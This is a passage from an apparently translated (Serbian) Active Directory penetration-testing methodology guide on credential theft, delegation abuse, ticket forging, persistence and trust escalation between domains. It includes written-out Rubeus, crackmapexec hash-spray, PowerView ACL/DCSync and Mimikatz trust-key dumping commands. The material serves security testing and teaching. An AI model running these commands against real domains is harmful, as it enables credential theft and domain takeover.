Рачунарски принципал може имати и излазну контролу над другим објектима рачунара или групама. Након што прибавите један, засебно проверите његова угнежђена чланства и ефективне ACL-ове: право уписа у други објекат рачунара може омогућити промену налога, а права чланства у групи могу довести до улоге за пријављивање. Sama oznaka za staged nalog, predvidljiva konvencija imenovanja ili `GenericWrite` veza ne dokazuju ceo put.

Čitljiva kopija `msDS-ManagedPassword` blob-a u datoteci, deljenom resursu ili rezervnoj kopiji predstavlja zaseban put izlaganja: ACL za LDAP čitanje ne može da zaštiti kopiju sačuvanu na drugom mestu. Pre tumačenja proverite da li su podaci blob upravljane lozinke i razlikujte to od ovlašćenog LDAP čitanja i izvođenja KDS osnovnog ključa.

### Kerberoast

Kerberoasting podrazumeva pribavljanje **TGS tiketa** koje koriste servisi povezani sa korisničkim nalozima i razbijanje njihove enkripcije — koja se zasniva na korisničkim lozinkama — **van mreže**.

Više o tome:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>Udaljena veza (RDP, SSH, FTP, Win-RM itd.)

Kada pribavite neke akreditive, možete proveriti da li imate pristup nekoj **mašini**. U tu svrhu možete koristiti **CrackMapExec** i pokušati da se povežete sa više servera koristeći različite protokole, u skladu sa skeniranjem portova.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>Lokalno povećanje privilegija

Ako ste kompromitovali akreditive ili sesiju kao običan korisnik domena i možete da pristupite **bilo kojoj mašini u domenu**, potražite način da **lokalno eskalirate privilegije i prikupite akreditive**. Lokalne administratorske privilegije mogu vam omogućiti da **izvučete heševe drugih korisnika** iz memorije (LSASS) i lokalnog skladišta (SAM).

U ovoj knjizi postoji cela stranica o [**lokalnoj eskalaciji privilegija u Windowsu**](../windows-local-privilege-escalation/index.html) i [**kontrolna lista**](../checklist-windows-privilege-escalation.md). Takođe, ne zaboravite da koristite [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite).

### <span class="translation-source-anchor" id="current-session-tickets"></span>Tiketi trenutne sesije

**Malo je verovatno** da ćete pronaći **tikete** u trenutnom korisničkom nalogu koji vam **daju dozvolu za pristup** neočekivanim resursima, ali možete proveriti:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>NTLM релеј

Ako imate akreditive domena ili korisničku sesiju, ponovo razmotrite NTLM [**napade posredovanjem (relay)**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack): tehnike autentifikovanog nabrajanja i prinude mogu otkriti puteve za relay koji nisu bili dostupni tokom izviđanja bez autentifikacije.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>Traženje akreditiva u računarskim deljenim resursima | SMB deljeni resursi

Sada kada imate neke osnovne akreditive, trebalo bi da proverite da li možete da **pronađete** neke **zanimljive datoteke koje se dele unutar AD-a**. To možete da uradite ručno, ali to je veoma dosadan i ponavljajući zadatak (posebno ako pronađete stotine dokumenata koje treba da proverite).

[**Pratite ovu vezu da biste saznali koje alate možete da koristite.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>Krađa NTLM akreditiva

Ako možete da **pristupite drugim računarima ili deljenim resursima** , možete da **postavite datoteke** (kao što je SCF datoteka) koje će, ako im neko pristupi, **pokrenuti NTLM autentifikaciju prema vama** , pa možete da **ukradete** **NTLM izazov** i razbijete ga:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 Noćna mora štampanja

Ova ranjivost je omogućavala svakom autentifikovanom korisniku da **kompromituje kontroler domena**.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>Ескалација привилегија у Active Directory-ју ПОМОЋУ привилегованих акредитива/сесије

**За следеће технике обичан корисник домена није довољан; потребне су вам посебне привилегије/акредитиви да бисте извели ове нападе.**

### <span class="translation-source-anchor" id="hash-extraction"></span>Извлачење хешева

Надамо се да сте успели да **компромитујете неки налог локалног администратора** помоћу алата [AsRepRoast](asreproast.md), [Password Spraying](password-spraying.md), [Kerberoast](kerberoast.md), [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), укључујући прослеђивање, [EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md), [локално ескалирате привилегије](../windows-local-privilege-escalation/index.html).\
Затим је време да извучете све хешеве из меморије и са локалног система.\
[**Прочитајте ову страницу о различитим начинима за добијање хешева.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>Пренос хеша

**Када добијете хеш корисника**, можете да га употребите за **лажно представљање** тог корисника.\
Потребан вам је неки **алат** који ће **обавити** **NTLM аутентификацију користећи** тај **хеш**, **или** можете да направите нову **сесију за пријаву** и **убаците** тај **хеш** у **LSASS**, тако да ће се тај **хеш користити** при свакој **NTLM аутентификацији**. То је последња опција коју користи mimikatz.\
[**Прочитајте ову страницу за више информација.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Overpass the Hash/Pass the Key

Циљ овог напада је да се **NTLM хеш корисника употреби за захтевање Kerberos тикета**, као алтернатива уобичајеном преносу хеша преко NTLM протокола. Зато ово може бити посебно **корисно у мрежама у којима је NTLM протокол онемогућен** и у којима је као протокол за аутентификацију дозвољен само **Kerberos** .


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Пренос тикета

У методи напада **Pass The Ticket (PTT)** , нападачи **краду корисников тикет за аутентификацију** , уместо његове лозинке или хеш вредности. Украдени тикет се затим користи за **лажно представљање корисника**, чиме се стиче неовлашћен приступ ресурсима и услугама унутар мреже.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>Поновна употреба акредитива

Ако имате **хеш** или **лозинку** **локалног администратора**, покушајте да се помоћу њих **пријавите локално** на друге **рачунаре** .

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> Имајте на уму да је ово прилично **упадљиво** , а **LAPS** би то **спречио** .

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>Злоупотреба MSSQL-а и поуздане везе

Ако корисник има привилегије за **приступ MSSQL инстанцама**, можда ће моћи да их употреби за **извршавање команди** на MSSQL хосту (ако ради као SA), да **украде** NetNTLM **хеш** или чак изведе **напад** **прослеђивањем**.\
Ако је MSSQL инстанца повезана као поуздана преко везе ка бази података са другом инстанцом, корисник који има привилегије над повезаном базом можда ће моћи да **искористи однос поверења за извршавање упита над другом инстанцом**. Овим поверењима се може ланчано повезивати, па на крају могу довести до погрешно конфигурисане базе података у којој корисник може да извршава команде.\
**Везе између база података функционишу чак и преко поверења између шума.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>Злоупотреба платформи за управљање ИТ ресурсима и примену софтвера

Пакети независних произвођача за попис и примену софтвера често омогућавају моћне путеве до акредитива и извршавања кода. Погледајте:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>Неограничена делегација

Ако пронађете било који објекат рачунара са атрибутом [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) и имате доменске привилегије на том рачунару, моћи ћете да извучете TGT-ове из меморије свих корисника који се пријаве на тај рачунар.\
Дакле, ако се **администратор домена пријави на рачунар**, моћи ћете да извучете његов TGT и да се представљате као он помоћу [Pass the Ticket](pass-the-ticket.md).\
Захваљујући ограниченој делегацији, можете чак и **аутоматски да компромитујете сервер за штампање** (надајмо се да ће то бити контролер домена).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>Ограничена делегација

Ако је кориснику или рачунару дозвољена „ограничена делегација“, моћи ће да се **представља као било који корисник ради приступа одређеним услугама на рачунару**.\
Затим, ако **компромитујете хеш** тог корисника/рачунара, моћи ћете да се **представљате као било који корисник** (чак и као администратор домена) ради приступа одређеним услугама.


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>Делегација заснована на ресурсима

Ако имате привилегију **WRITE** над објектом удаљеног рачунара у Active Directory-ју, можете да постигнете извршавање кода са **повишеним привилегијама**:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>Злоупотреба дозвола/ACL-ова

Компромитовани корисник може имати неке **занимљиве привилегије над одређеним објектима домена** , које вам могу омогућити да се бочно **крећете** /**повисите** привилегије.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>Злоупотреба услуге реда за штампање

Откривање **услуге Spool која ослушкује** у домену може се **злоупотребити** за **прибављање нових акредитива** и **повишавање привилегија**.


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>Злоупотреба сесија других корисника

Ако **други корисници** **приступе** **компромитованом** рачунару, могуће је **прикупити акредитиве из меморије** , па чак и **убацити beacon-е у њихове процесе** како бисте се представљали као они.\
Корисници обично приступају систему преко RDP-а, па ево како да изведете неколико напада на RDP сесије других корисника:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS** обезбеђује систем за управљање **лозинком локалног администратора** на рачунарима придруженим домену, тако да је она **насumiчно генерисана**, јединствена и често се **мења**. Ове лозинке се чувају у Active Directory-ју, а приступ се помоћу ACL-ова ограничава само на овлашћене кориснике. Уз довољне дозволе за приступ овим лозинкама, могуће је прећи на друге рачунаре.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>Крађа сертификата

За упис у AD CS, мапирање сертификата и набрајање пре покушаја крађе сертификата или злоупотребе шаблона погледајте [преглед AD сертификата](ad-certificates.md).

**Прикупљање сертификата** са компромитоване машине могло би да буде начин за ескалацију привилегија у окружењу:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>Злоупотреба шаблона сертификата

Ако су конфигурисани **рањиви шаблони** , могуће их је злоупотребити за ескалацију привилегија:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>Активности након експлоатације са налогом високих привилегија

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>Извлачење акредитива домена

Када добијете привилегије **администратора домена** или, још боље, **администратора предузећа** , можете да **извучете** **базу података домена**: _ntds.dit_.

[**Више информација о нападу DCSync можете пронаћи овде**](dcsync.md).

[**Више информација о крађи датотеке NTDS.dit можете пронаћи овде**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

Читљиву резервну архиву која садржи `ntds.dit` заједно са `SYSTEM` кошницом треба сматрати изложеним материјалом директоријума чак и пре распакивања. Застарели хеш лозинке не значи да су остали атрибути објекта безбедни: поља као што је `description` могу да садрже акредитиве или оперативне белешке. Најпре прегледајте називе чланова архиве, а издвојени садржај базе података држите ван уобичајеног излаза набрајања.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>Ескалација привилегија као механизам за опстанак

Неке од претходно разматраних техника могу да се користе за одржавање приступа.\
На пример, можете:

- Учинити кориснике рањивим на [**Kerberoast**](kerberoast.md)

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- Учинити кориснике рањивим на [**ASREPRoast**](asreproast.md)

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- Доделити кориснику привилегије [**DCSync**](#dcsync)

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>Сребрна карта

Напад **сребрном картом** креира **легитимну карту за доделу услуге (TGS)** за одређену услугу помоћу **NTLM хеша** (на пример, **хеша налога рачунара**). Овај метод се користи за **приступ привилегијама услуге**.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>Златна карта

Напад **златном картом** подразумева да нападач добије приступ **NTLM хешу налога krbtgt** у окружењу Active Directory (AD). Овај налог је посебан јер се користи за потписивање свих **карти за доделу карте (TGT)**, које су неопходне за аутентификацију у AD мрежи.

Када нападач прибави овај хеш, може да креира **TGT-ове** за било који налог који изабере (напад сребрном улазницом).


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>Дијамантска улазница

Оне су попут златних улазница, али су фалсификоване тако да **заобилазе уобичајене механизме за откривање златних улазница.**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**Одржавање приступа налогу помоћу сертификата**

**Поседовање сертификата налога или могућност њиховог захтевања** веома је добар начин да се одржи приступ корисничком налогу (чак и ако корисник промени лозинку):


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**Одржавање приступа домену помоћу сертификата**

**Сертификати се могу користити и за одржавање приступа домену са високим привилегијама:**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>Група AdminSDHolder

Објекат **AdminSDHolder** у Active Directory-ју обезбеђује сигурност **привилегованих група** (попут Domain Admins и Enterprise Admins) тако што на те групе примењује стандардну **листу контроле приступа (ACL)** како би спречио неовлашћене измене. Међутим, ова функција се може злоупотребити: ако нападач измени ACL објекта AdminSDHolder тако да обичном кориснику додели потпун приступ, тај корисник добија широку контролу над свим привилегованим групама. Ова безбедносна мера, намењена заштити, тако може да има супротан ефекат и омогући неовлашћен приступ ако се пажљиво не надзире.

[**Више информација о групи AdminDSHolder потражите овде.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>Акредитиви DSRM-а

На сваком **контролеру домена (DC)** постоји налог **локалног администратора** . Стицањем администраторских права на таквој машини, хеш локалног администратора може да се извуче помоћу алатке **mimikatz**. Након тога је потребно изменити регистар да би се **омогућило коришћење ове лозинке**, чиме се омогућава даљински приступ налогу локалног администратора.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>Одржавање приступа помоћу ACL-а

Можете **доделити** **посебне дозволе** **кориснику** над одређеним објектима домена, што ће му омогућити да **у будућности ескалира привилегије**.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>Безбедносни дескриптори

**Безбедносни дескриптори** се користе за **чување** **дозвола** које **објекат** има **над** другим **објектом**. Ако можете да унесете само **малу** **измену** у **безбедносни дескриптор** објекта, можете да стекнете веома значајне привилегије над тим објектом, а да не морате да будете члан привилеговане групе.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>Динамички објекти за антифорензику / избегавање откривања

Злоупотребите помоћну класу `dynamicObject` за креирање краткотрајних принципала/ГПО-а/DNS записа са атрибутима `entryTTL`/`msDS-Entry-Time-To-Die`; они се сами бришу без tombstone записа, уклањајући LDAP доказе, али остављајући заостале SID-ове, неисправне референце `gPLink` или кеширане DNS одговоре (нпр. загађење ACE-ова у AdminSDHolder-у или злонамерна преусмеравања преко `gPCFileSysPath`/DNS-а интегрисаног у AD).

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### <span class="translation-source-anchor" id="skeleton-key"></span>Кључ од костура

Измените **LSASS** у меморији да бисте успоставили **универзалну лозинку** која омогућава приступ свим налозима домена.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>Прилагођени SSP

[Овде сазнајте шта је SSP (Security Support Provider — добављач безбедносне подршке).](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
Можете да направите **сопствени SSP** да бисте **прикупљали** **текстуалне** **акредитиве** који се користе за приступ рачунару.


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

Региструје **нови контролер домена** у AD-у и користи га за **слање атрибута** (SIDHistory, SPN-ови...) одређеним објектима, а да при томе **не** оставља никакве **дневнике** о **изменама**. Потребне су вам привилегије **администратора домена (DA)** и морате бити унутар **коренског домена**.\
Имајте на уму да ће се, ако употребите погрешне податке, појавити прилично ружни дневници.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>Одржавање приступа помоћу LAPS-а

Раније смо говорили о томе како да ескалирате привилегије ако имате **довољно дозвола за читање LAPS лозинки**. Међутим, те лозинке се могу користити и за **одржавање трајног приступа**.\
Погледајте:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>Ескалација привилегија у шуми — поверења домена

Microsoft сматра **шуму** безбедносном границом. То значи да **компромитовање једног домена потенцијално може довести до компромитовања целе шуме**.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Osnovne informacije

[**Поверење домена**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>) је безбедносни механизам који омогућава кориснику из једног **домена** да приступи ресурсима у другом **домену**. Оно у суштини успоставља везу између система за потврду идентитета два домена, омогућавајући несметан проток провера идентитета. Када домени успоставе поверење, размењују и чувају одређене **кључеве** у својим **контролерима домена (DC-овима)**, који су од пресудног значаја за интегритет поверења.

У уобичајеном случају, ако корисник жели да приступи услузи у **домену од поверења**, прво мора да затражи посебну тикет-карту, познату као **међудоменски TGT** , од DC-а свог домена. Овај TGT је шифрован дељеним **кључем** о коме су се оба домена договорила. Корисник затим предаје овај TGT **DC-у домена од поверења** да би добио тикет за услугу (**TGS**). Када DC домена од поверења успешно потврди међудоменски TGT, издаје TGS који кориснику омогућава приступ услузи.

**Кораци**:

1. **Клијентски рачунар** у **Домену 1** започиње поступак тако што помоћу свог **NTLM хеша** затражи **тикет за доделу тикета (TGT)** од свог **контролера домена (DC1)**.
2. DC1 издаје нови TGT ако је клијент успешно аутентификован.
3. Klijent zatim od DC1 traži **međudomenski TGT** , koji je potreban za pristup resursima u **domenu 2**.
4. Međudomenski TGT je šifrovan **ključem poverenja** koji DC1 i DC2 dele u okviru dvosmernog poverenja između domena.
5. Klijent prosleđuje međudomenski TGT **kontroleru domena 2 (DC2)**.
6. DC2 proverava međudomenski TGT pomoću zajedničkog ključa poverenja i, ako je važeći, izdaje **ulaznicu za uslugu za izdavanje ulaznica (TGS)** za server u domenu 2 kojem klijent želi da pristupi.
7. Na kraju, klijent prosleđuje ovaj TGS serveru, šifrovan hešom naloga servera, da bi pristupio usluzi u domenu 2.

### <span class="translation-source-anchor" id="different-trusts"></span>Različiti odnosi poverenja

Važno je napomenuti da **poverenje može biti jednosmerno ili dvosmerno**. U slučaju dvosmernog poverenja, oba domena veruju jedan drugom, dok je u odnosu **jednosmernog** poverenja jedan domen **pouzdani** , a drugi **domen koji ukazuje poverenje** . U ovom drugom slučaju, **resursima u domenu koji ukazuje poverenje moći ćete da pristupite samo iz pouzdanog domena**.

Ako domen A veruje domenu B, A je domen koji ukazuje poverenje, a B je pouzdani domen. Pored toga, u **domenu A** ovo se naziva **izlazno poverenje**, a u **domenu B** **ulazno poverenje**.

**Različiti odnosi poverenja**

- **Poverenje roditelj–dete**: Ovo je uobičajeno podešavanje unutar iste šume, gde domen dete automatski ima dvosmerno tranzitivno poverenje sa svojim roditeljskim domenom. To znači da zahtevi za autentifikaciju mogu neometano da se prenose između roditeljskog domena i domena deteta.
- **Unakrsno povezano poverenje**: Poznato i kao „prečica poverenja“, uspostavlja se između domena dece radi ubrzavanja procesa prosleđivanja. U složenim šumama, prosleđivanje zahteva za autentifikaciju obično mora da ide do korenskog domena šume, a zatim do ciljnog domena. Uspostavljanjem unakrsnih veza skraćuje se put, što je posebno korisno u geografski rasprostranjenim okruženjima.
- **Spoljašnje poverenje**: Uspostavlja se između različitih, nepovezanih domena i po svojoj prirodi nije tranzitivno. Prema [Microsoftovoj dokumentaciji](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>), spoljašnje poverenje je korisno za pristup resursima u domenu izvan trenutne šume koji nije povezan poverenjem između šuma. Bezbednost se dodatno ojačava filtriranjem SID-ova kod spoljašnjeg poverenja.
- **Poverenje korena stabla**: Ova poverenja se automatski uspostavljaju između korenskog domena šume i novododatog korena stabla. Iako se ne sreću često, poverenja korena stabla važna su za dodavanje novih stabala domena u šumu, jer im omogućavaju da zadrže jedinstveno ime domena i obezbeđuju dvosmernu tranzitivnost. Više informacija možete pronaći u [Microsoftovom vodiču](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>).
- **Poverenje između šuma**: Ova vrsta poverenja je dvosmerno tranzitivno poverenje između korenskih domena dveju šuma, a uključuje i filtriranje SID-ova radi veće bezbednosti.
- **MIT poverenje**: Ova poverenja se uspostavljaju sa Kerberos domenima koji nisu Windows domeni i usklađeni su sa standardom [RFC4120](https://tools.ietf.org/html/rfc4120). MIT poverenja su nešto specijalizovanija i namenjena su okruženjima koja zahtevaju integraciju sa sistemima zasnovanim na Kerberosu izvan Windows ekosistema.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>Druge razlike u **odnosima poverenja**

- Однос поверења такође може бити **транзитиван** (A верује B-у, B верује C-у, па A верује C-у) или **нетранзитиван**.
- Однос поверења може се успоставити као **двосмерно поверење** (обоје верују једно другом) или као **једносмерно поверење** (само једна страна верује другој).

### <span class="translation-source-anchor" id="attack-path"></span>Пут напада

1. **Набројте** односе поверења
2. Проверите да ли неки **безбедносни принципал** (корисник/група/рачунар) има **приступ** ресурсима **другог домена**, можда преко ACE уноса или чланства у групама другог домена. Потражите **односе између домена** (вероватно је управо због тога успостављено поверење).
   1. И у овом случају, Kerberoast би могао бити још једна опција.
3. **Компромитујте** **налоге** који могу да **послуже за прелазак** између домена.

Нападачи који могу да приступе ресурсима у другом домену то могу да учине помоћу три главна механизма:

- **Чланство у локалној групи**: Принципали могу бити додати у локалне групе на машинама, као што је група „Administrators“ на серверу, чиме добијају значајну контролу над том машином.
- **Чланство у групи спољног домена**: Принципали такође могу бити чланови група у спољном домену. Међутим, ефикасност овог метода зависи од врсте поверења и домета групе.
- **Листе за контролу приступа (ACL)**: Принципали могу бити наведени у **ACL-у**, нарочито као ентитети у **ACE-овима** у оквиру **DACL-а**, чиме им се омогућава приступ одређеним ресурсима. За оне који желе детаљније да се упознају са механизмима ACL-ова, DACL-ова и ACE-ова, бела књига под називом „[ACE Up The Sleeve](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)“ представља непроцењив ресурс.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>Пронађите спољне кориснике/групе са дозволама

Можете да проверите **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** да бисте пронашли стране безбедносне принципале у домену. То ће бити корисници/групе из **спољног домена/шуме**.

Ово можете да проверите у алатки **BloodHound** или помоћу PowerView-а:

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>Ескалација привилегија са подређеног на надређени домен шуме

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

Други начини за набрајање поверења домена:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> Постоје **2 кључа поверења**, један за _Child --> Parent_ , а други за _Parent_ --> _Child_.\
> Можете да употребите онај који користи тренутни домен помоћу:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>Убацивање SID историје

Ескалирајте привилегије до администратора предузећа у подређеном/надређеном домену злоупотребом поверења путем убацивања SID историје:


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>Искоришћавање уписивог Configuration NC-а

Кључно је разумети како може да се искористи контекст именовања конфигурације (NC). Configuration NC служи као централно складиште података о конфигурацији за целу шуму у окружењима Active Directory (AD). Ovi podaci se repliciraju na svaki kontroler domena (DC) unutar šume, pri čemu kontroleri domena sa mogućnošću upisa održavaju kopiju konfiguracionog NC-a u koju je moguće upisivati. Da bi se ovo iskoristilo, neophodne su **SYSTEM privilegije na kontroleru domena**, po mogućstvu na kontroleru domena podređenog domena.

**Povezivanje GPO-a sa lokacijom korenskog kontrolera domena**

Kontejner Sites u konfiguracionom NC-u sadrži informacije o lokacijama svih računara pridruženih domenu u AD šumi. Napadači sa SYSTEM privilegijama na bilo kom kontroleru domena mogu da povežu GPO-ove sa lokacijama korenskih kontrolera domena. Ovim postupkom potencijalno se ugrožava korenski domen manipulisanjem smernicama koje se primenjuju na te lokacije.

За детаљније информације, можете истражити рад о [заобилажењу SID филтрирања](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4).<sup>[[12]](#references)</sup> За практичан поступак повезивања локација из контролера домена детета, погледајте [повезивање GPO-а локације између домена](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc).

**Ugrožavanje bilo kog gMSA naloga u šumi**

Jedan od vektora napada podrazumeva ciljanje privilegovanih gMSA naloga u domenu. KDS Root ključ, neophodan za izračunavanje lozinki gMSA naloga, čuva se u konfiguracionom NC-u. Uz SYSTEM privilegije na bilo kom kontroleru domena moguće je pristupiti KDS Root ključu i izračunati lozinke za bilo koji gMSA nalog u šumi.

Detaljnu analizu i uputstvo korak po korak možete pronaći u:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

Dopunski napad na delegirani MSA (BadSuccessor – zloupotreba atributa migracije):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

Dodatno istraživanje iz spoljnog izvora: [napadi Golden gMSA Trust](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**Napad izmenom šeme**

Ova metoda zahteva strpljenje, odnosno čekanje da se kreiraju novi privilegovani AD objekti. Napadač sa SYSTEM privilegijama može da izmeni AD šemu tako da bilo kom korisniku dodeli potpunu kontrolu nad svim klasama. To može dovesti do neovlašćenog pristupa novokreiranim AD objektima i preuzimanja kontrole nad njima.

Dodatne informacije dostupne su u tekstu o [napadima poverenja izmenom šeme](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6).<sup>[[14]](#references)</sup>

**Od DA do EA pomoću ADCS ESC5**

Ranjivost ADCS ESC5 cilja kontrolu nad objektima infrastrukture javnih ključeva (PKI) radi kreiranja šablona sertifikata koji omogućava autentifikaciju kao bilo koji korisnik u šumi. Budući da se PKI objekti nalaze u konfiguracionom NC-u, kompromitovanje podređenog kontrolera domena sa mogućnošću upisa omogućava izvođenje napada ESC5.

Više detalja možete pronaći u tekstu [Od DA do EA pomoću ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/).<sup>[[15]](#references)</sup> U scenarijima bez ADCS-a, napadač može da podesi neophodne komponente, kao što je opisano u tekstu [Podizanje privilegija od administratora podređenog domena do administratora preduzeća](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>Spoljni domen šume – jednosmerno (dolazno) ili dvosmerno poverenje

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

